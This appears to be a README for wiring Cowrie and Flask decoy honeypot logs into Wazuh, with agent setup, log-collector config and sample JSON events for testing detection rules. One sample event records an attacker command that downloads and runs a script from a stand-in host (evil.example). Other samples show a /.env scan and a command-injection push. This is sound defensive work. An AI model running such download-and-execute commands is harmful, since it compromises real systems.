# Wiring the honeypots into Wazuh

Both sensors live on the **honeypot VPS**, which runs a **Wazuh agent** that ships the
two JSON logs to your existing **Wazuh manager**. No Filebeat on the honeypot — the
agent's log collector does it.

## 1. Install + register the agent (on the honeypot VPS)

```bash
# add the Wazuh repo (4.x), then:
sudo apt-get install -y wazuh-agent
# point it at your manager and register:
sudo WAZUH_MANAGER="<MANAGER_IP>" WAZUH_AGENT_NAME="honeypot-01" \
     /var/ossec/bin/agent-auth -m <MANAGER_IP>
sudo sed -i "s|<address>.*</address>|<address><MANAGER_IP></address>|" /var/ossec/etc/ossec.conf
```

## 2. Tell the agent to read both logs

Edit **`/var/ossec/etc/ossec.conf`** on the honeypot and add these two `<localfile>`
blocks inside `<ossec_config>`. `log_format=json` is what makes every key a dynamic
field the rules can match.

```xml
  <!-- Cowrie SSH honeypot (JSON event log) -->
  <localfile>
    <log_format>json</log_format>
    <location>/home/cowrie/cowrie/var/log/cowrie/cowrie.json</location>
  </localfile>

  <!-- Flask C2 decoy panel (JSON lines) -->
  <localfile>
    <log_format>json</log_format>
    <location>/var/log/flask-honeypot/honeypot.log</location>
  </localfile>
```

Make sure the agent can read them:

```bash
sudo usermod -aG cowrie wazuh 2>/dev/null || true   # cowrie.json is group-readable
sudo chmod 0644 /var/log/flask-honeypot/honeypot.log
sudo systemctl restart wazuh-agent
```

## 3. Install rules + decoder (on the MANAGER)

```bash
sudo cp local_rules.xml   /var/ossec/etc/rules/local_rules.xml
sudo cp local_decoder.xml /var/ossec/etc/decoders/local_decoder.xml   # optional enrichment
sudo chown wazuh:wazuh /var/ossec/etc/rules/local_rules.xml /var/ossec/etc/decoders/local_decoder.xml
sudo /var/ossec/bin/wazuh-control restart
```

## 4. Validate every rule with `wazuh-logtest` (on the MANAGER)

Run `sudo /var/ossec/bin/wazuh-logtest` and paste each sample line below. Confirm the
listed rule id fires.

**Cowrie — failed login (feeds brute force 100102):** → rule **100101**
```json
{"eventid":"cowrie.login.failed","username":"root","password":"123456","message":"login attempt [root/123456] failed","sensor":"c2-prod-01","timestamp":"2026-11-28T10:00:00.000Z","src_ip":"185.220.101.5","session":"a1b2c3"}
```
Paste it **6 times quickly** to trip the frequency rule → rule **100102** (SSH brute force).

**Cowrie — successful decoy login:** → rule **100103**
```json
{"eventid":"cowrie.login.success","username":"root","password":"toor","message":"login attempt [root/toor] succeeded","sensor":"c2-prod-01","timestamp":"2026-11-28T10:01:00.000Z","src_ip":"185.220.101.5","session":"a1b2c3"}
```

**Cowrie — command executed:** → rule **100104**
```json
{"eventid":"cowrie.command.input","input":"wget http://evil.example/x.sh; chmod +x x.sh; ./x.sh","message":"CMD: ...","sensor":"c2-prod-01","timestamp":"2026-11-28T10:02:00.000Z","src_ip":"185.220.101.5","session":"a1b2c3"}
```

**Flask — HTTP scan:** → rule **100201**
```json
{"timestamp":"2026-11-28T10:03:00+00:00","eventid":"flask.scan","src_ip":"45.9.148.3","http_method":"GET","path":"/.env","user_agent":"curl/8.4.0","referer":"-","note":"unknown path"}
```

**Flask — decoy admin login success:** → rule **100204**
```json
{"timestamp":"2026-11-28T10:04:00+00:00","eventid":"flask.login.success","src_ip":"45.9.148.3","http_method":"POST","path":"/login","user_agent":"Mozilla/5.0","username":"admin","password":"c2-admin-2024"}
```

**Flask — the money shot (POST /push):** → rule **100205**
```json
{"timestamp":"2026-11-28T10:05:00+00:00","eventid":"flask.push","src_ip":"45.9.148.3","http_method":"POST","path":"/push","user_agent":"python-requests/2.31.0","body":"{\"target\":\"all\",\"cmd\":\"id;uname -a\"}","content_type":"application/json","auth_header":"Bearer FAKE"}
```

## Notes

- **Frequency tuning:** rule 100102/100203 use `frequency="5" timeframe="60"`. Depending
  on your Wazuh version the alert fires on the 5th–6th event in the window. Adjust
  `frequency` if you want a stricter/looser "> 5 per minute" threshold.
- If a rule doesn't fire, re-check in logtest that the event decoded as `json` and that
  `eventid` / `src_ip` appear in the decoded fields. 90% of issues are the agent not
  reading the file (permissions) or `log_format` not set to `json`.
